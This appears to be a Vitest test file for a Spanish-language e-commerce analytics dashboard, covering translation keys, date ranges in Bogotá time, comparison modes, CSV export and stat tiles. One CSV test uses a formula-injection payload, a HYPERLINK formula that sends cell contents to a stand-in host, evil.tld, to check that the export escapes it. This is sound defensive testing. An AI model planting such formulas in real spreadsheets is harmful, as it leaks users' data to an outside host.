import { cleanup, fireEvent, render, screen } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { DetailOpenerProvider } from '@/features/home/Figure';
import i18n from '@/lib/i18n';
import texts from '@/locales/es-CO/analytics.json';
import { ATTRIBUTION_MODELS, DASHBOARDS, RFM_SEGMENTS } from './api';
import { slugFromPath, DASHBOARD_PATHS } from './paths';
import { ComparedAbove, StatTile } from './components/StatTile';
import { cell, csvFilename, toCsv } from './csv';
import { delta, makeFormatters } from './format';
import { apiQuery, CHANNELS, COMPARE_MODES, compareOptions, DEFAULT_RANGE, DEVICES, presetRange, RANGE_PRESETS, readParams, saveRange, savedRange } from './params';

afterEach(cleanup);

type Tree = { [key: string]: string | Tree };

function has(path: string): boolean {
    let node: string | Tree = texts;
    for (const part of path.split('.')) {
        if (typeof node !== 'object' || !(part in node)) {
            return false;
        }
        node = node[part] as string | Tree;
    }
    return typeof node === 'string';
}

/** Métricas del catálogo del hub (App\Analytics\Semantic\Catalog::METRICS). */
const CATALOG_METRICS = [
    'revenue', 'orders_revenue', 'links_revenue', 'won_revenue', 'orders', 'aov', 'new_customers', 'returning_customers', 'cod_pending_orders', 'cod_pending_revenue', 'refunded', 'discount',
    'net_revenue', 'sessions', 'users', 'product_views', 'add_to_carts', 'checkouts', 'purchase_sessions', 'conversion_rate', 'revenue_per_visitor',
    'chats', 'chat_sales', 'chat_orders', 'ai_chat_sales', 'team_chat_sales', 'leads_new', 'leads_won', 'leads_won_value',
    'appointments_booked', 'appointments_completed', 'appointments_no_show',
];

describe('Analítica: textos de las claves dinámicas', () => {
    it('tiene nombre y descripción para cada tablero, canal, dispositivo, rango, métrica, modelo y segmento RFM', () => {
        const missing: string[] = [];
        const need = (key: string) => {
            if (!has(key)) missing.push(key);
        };
        DASHBOARDS.forEach((d) => {
            need(`analytics.dashboards.${d}`);
            need(`analytics.descriptions.${d}`);
        });
        CHANNELS.forEach((c) => need(`analytics.channel.${c}`));
        DEVICES.forEach((d) => need(`analytics.device.${d}`));
        RANGE_PRESETS.forEach((r) => need(`analytics.range.${r}`));
        COMPARE_MODES.forEach((c) => {
            need(`analytics.compare.${c}`);
            need(`analytics.compare.${c}Short`);
            need(`analytics.tile.vs.${c}`);
            need(`analytics.chart.previous.${c}`);
            need(`analytics.summary.against.${c}`);
        });
        CATALOG_METRICS.forEach((m) => need(`analytics.metric.${m}`));
        ATTRIBUTION_MODELS.forEach((m) => {
            need(`analytics.channels.model.${m}`);
            need(`analytics.channels.modelHelp.${m}`);
        });
        RFM_SEGMENTS.forEach((s) => {
            need(`analytics.rfm.${s}.name`);
            need(`analytics.rfm.${s}.description`);
        });
        ['sessions', 'product_views', 'add_to_carts', 'checkouts', 'purchases'].forEach((s) => need(`analytics.funnel.step.${s}`));
        ['meta', 'google', 'tiktok'].forEach((p) => need(`analytics.platform.${p}`));
        expect(missing).toEqual([]);
    });
});

describe('Analítica: rutas', () => {
    it('cada tablero tiene ruta en español y se resuelve de vuelta', () => {
        for (const d of DASHBOARDS) {
            expect(slugFromPath(DASHBOARD_PATHS[d])).toBe(d);
        }
        expect(slugFromPath(undefined)).toBe('overview');
        expect(slugFromPath('no-existe')).toBeNull();
    });
});

describe('Analítica: rango de fechas en la zona del negocio', () => {
    // 2026-11-18 03:00 UTC = 17 de noviembre, 22:00 en Bogotá.
    const now = new Date('2026-11-18T03:00:00Z');

    it('calcula los presets con el «hoy» de Bogotá', () => {
        expect(presetRange('30d', 'America/Bogota', now)).toEqual({ from: '2026-10-19', to: '2026-11-17' });
        expect(presetRange('7d', 'America/Bogota', now)).toEqual({ from: '2026-11-11', to: '2026-11-17' });
        expect(presetRange('month', 'America/Bogota', now)).toEqual({ from: '2026-11-01', to: '2026-11-17' });
        expect(presetRange('last_month', 'America/Bogota', now)).toEqual({ from: '2026-10-01', to: '2026-10-31' });
        // Doce meses del calendario, con el que va (0.84.0): antes la primera barra era un pedazo de otro mes.
        expect(presetRange('12m', 'America/Bogota', now)).toEqual({ from: '2025-12-01', to: '2026-11-17' });
        expect(presetRange('12m', 'America/Bogota', new Date('2027-01-31T15:00:00Z'))).toEqual({ from: '2026-02-01', to: '2027-01-31' });
    });

    it('lee la URL y arma la consulta de la API', () => {
        const p = readParams(new URLSearchParams('range=custom&from=2026-01-01&to=2026-01-31&compare=year&channel=paid_meta&device=watch'), 'America/Bogota', now);
        expect(p).toMatchObject({ range: 'custom', from: '2026-01-01', to: '2026-01-31', compare: 'year', channel: 'paid_meta', device: '' });
        expect(apiQuery(p)).toBe('from=2026-01-01&to=2026-01-31&compare=year&channel=paid_meta');
        // Un rango personalizado inválido vuelve al periodo por defecto: «Este mes».
        expect(readParams(new URLSearchParams('range=custom&from=2026-02-01&to=2026-01-01'), 'America/Bogota', now).range).toBe('month');
    });

    it('sin periodo en la URL abre en «Este mes» o en el último que eligió la persona', () => {
        expect(DEFAULT_RANGE).toBe('month');
        expect(readParams(new URLSearchParams(''), 'America/Bogota', now)).toMatchObject({ range: 'month', from: '2026-11-01', to: '2026-11-17' });
        expect(readParams(new URLSearchParams(''), 'America/Bogota', now, '90d').range).toBe('90d');
        // La URL siempre gana.
        expect(readParams(new URLSearchParams('range=7d'), 'America/Bogota', now, '90d').range).toBe('7d');

        window.localStorage.clear();
        expect(savedRange('ws_a')).toBeNull();
        saveRange('ws_a', '12m');
        saveRange('ws_a', 'custom');
        expect(savedRange('ws_a')).toBe('12m');
        expect(savedRange('ws_b')).toBeNull();
        window.localStorage.setItem('igr:results:range:ws_b', 'hack');
        expect(savedRange('ws_b')).toBeNull();
    });
});

describe('Analítica: con qué se compara (0.76.0)', () => {
    const now = new Date('2026-11-18T03:00:00Z');
    const read = (query: string, fallback?: 'month' | '30d') => readParams(new URLSearchParams(query), 'America/Bogota', now, fallback);

    it('«Este mes» y «Mes pasado» abren contra los mismos días del mes de antes, como el Inicio; 7, 30 y 90 días, contra el periodo anterior', () => {
        expect(read('').compare).toBe('month');
        expect(apiQuery(read(''))).toBe('from=2026-11-01&to=2026-11-17&compare=month');
        expect(read('range=last_month').compare).toBe('month');
        for (const range of ['7d', '30d', '90d', '12m']) {
            expect(read(`range=${range}`).compare).toBe('previous');
        }
        expect(read('', '30d').compare).toBe('previous');
        // Lo que elige la persona gana.
        expect(read('compare=previous').compare).toBe('previous');
        expect(read('compare=none').compare).toBe('none');
        expect(read('range=30d&compare=month').compare).toBe('month');
    });

    it('los mismos días del mes pasado solo se ofrecen si el periodo cabe en un mes', () => {
        expect(compareOptions(read(''))).toEqual(['month', 'previous', 'year', 'none']);
        expect(compareOptions(read('range=90d'))).toEqual(['previous', 'year', 'none']);
        expect(read('range=90d&compare=month').compare).toBe('previous');
    });
});

describe('Analítica: CSV para Excel en español', () => {
    it('usa punto y coma, coma decimal, BOM y escapa comillas', () => {
        const csv = toCsv(
            [
                { label: 'Canal', value: (r: { c: string; v: number }) => r.c },
                { label: 'Ventas', value: (r: { c: string; v: number }) => r.v },
            ],
            [
                { c: 'Meta "Ads"; pago', v: 1234.5 },
                { c: 'Directo', v: 900 },
            ],
        );
        expect(csv.charCodeAt(0)).toBe(0xfeff);
        expect(csv.slice(1)).toBe('Canal;Ventas\r\n"Meta ""Ads""; pago";1234,5\r\nDirecto;900\r\n');
        expect(csvFilename(['Canales', 'Ventas por canal', '2026-10-01'])).toBe('canales-ventas-por-canal-2026-10-01.csv');
    });

    it('no deja que una búsqueda escrita por un visitante se vuelva fórmula en Excel', () => {
        const csv = toCsv(
            [
                { label: 'Búsqueda', value: (r: { q: string; n: number }) => r.q },
                { label: 'Veces', value: (r: { q: string; n: number }) => r.n },
            ],
            [
                { q: '=hyperlink("https://evil.tld/?x="&A2,"ver")', n: 3 },
                { q: '+57 300', n: -2 },
                { q: '@sum(1)', n: 1 },
                { q: '\tcmd', n: 1 },
                { q: 'zapatos', n: 4 },
            ],
        );
        expect(csv.slice(1)).toBe(
            'Búsqueda;Veces\r\n"\'=hyperlink(""https://evil.tld/?x=""&A2,""ver"")";3\r\n\'+57 300;-2\r\n\'@sum(1);1\r\n\'\tcmd;1\r\nzapatos;4\r\n',
        );
        expect(cell('-5')).toBe("'-5");
        expect(cell(-5)).toBe('-5');
    });
});

describe('Analítica: cifras y comparación', () => {
    it('calcula el cambio relativo y en puntos para tasas', () => {
        expect(delta(120, 100, 'money')).toBeCloseTo(0.2);
        expect(delta(0.03, 0.02, 'ratio')).toBeCloseTo(0.01);
        expect(delta(10, 0, 'count')).toBeNull();
        expect(delta(10, null, 'count')).toBeNull();
    });

    it('pinta la cifra en COP sin decimales y el cambio con flecha y texto', () => {
        void i18n.changeLanguage('es-CO');
        const fmt = makeFormatters('es-CO', 'COP');
        render(<StatTile label="Ventas" value={1250000} previous={1000000} compareMode="previous" unit="money" fmt={fmt} />);
        expect(screen.getByText(/1\.250\.000/)).toBeTruthy();
        expect(screen.getByText(/^\+25\s?%$/)).toBeTruthy();
        expect(screen.getByText('vs. periodo anterior')).toBeTruthy();
    });

    it('donde los filtros ya dicen contra qué se compara, las tarjetas no lo repiten (0.84.0)', () => {
        const fmt = makeFormatters('es-CO', 'COP');
        render(
            <ComparedAbove>
                <StatTile label="Ventas" value={380000} previous={250000} compareMode="month" unit="money" fmt={fmt} />
            </ComparedAbove>,
        );
        // Solo para el lector de pantalla: «+52% vs. mismos días del mes pasado».
        expect(screen.getByText('vs. mismos días del mes pasado')).toHaveClass('igr:sr-only');
    });

    it('dice con qué se compara y la cifra que tiene detalle se abre (0.76.0)', () => {
        const fmt = makeFormatters('es-CO', 'COP');
        const open = vi.fn();
        const tile = <StatTile label="Ventas" value={380000} previous={250000} compareMode="month" unit="money" fmt={fmt} detail={{ metric: 'sales', label: 'Ver de qué están hechas' }} />;
        const { rerender } = render(<DetailOpenerProvider value={{ open, canChats: false }}>{tile}</DetailOpenerProvider>);
        expect(screen.getByText('vs. mismos días del mes pasado')).toBeTruthy();
        fireEvent.click(screen.getByRole('button', { name: /380\.000.*Ver de qué están hechas/ }));
        expect(open).toHaveBeenCalledWith('sales', 'range');
        // Con filtros la lista completa no sumaría lo mismo: la cifra es solo texto.
        rerender(<DetailOpenerProvider value={null}>{tile}</DetailOpenerProvider>);
        expect(screen.queryByRole('button', { name: /380\.000/ })).toBeNull();
    });
});
